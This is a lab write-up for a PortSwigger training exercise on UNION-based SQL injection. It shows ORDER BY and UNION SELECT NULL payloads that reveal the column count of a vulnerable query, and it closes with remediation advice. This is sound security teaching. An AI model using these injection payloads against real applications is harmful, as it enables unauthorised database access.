# Lab: SQL Injection UNION Attack, Determining the Number of Columns Returned by the Query

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection UNION attack, determining the number of columns returned by the query](https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns)

## Overview

Before executing a UNION-based SQL injection attack, the number of columns in the original query must be determined. This lab teaches two techniques: `ORDER BY` probing and `UNION SELECT NULL` probing.

## Key Concepts

- **ORDER BY probing:** Incrementally increase the column index in `ORDER BY N` until an error occurs — the last successful value is the column count.
- **UNION SELECT NULL probing:** Add NULLs one at a time to `UNION SELECT NULL,NULL,...` until no error — NULLs are compatible with any data type.

## Attack Flow

### Step 1 — Probe with ORDER BY

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 4--  ← error: "The ORDER BY position number 4 is out of range"
```

→ 3 columns.

### Step 2 — Confirm with UNION SELECT NULL

```
' UNION SELECT NULL,NULL,NULL--
```

No error → 3 columns confirmed. Lab solved by returning an extra row.

## Remediation

- Use parameterised queries.
- Avoid revealing SQL error messages in production responses.
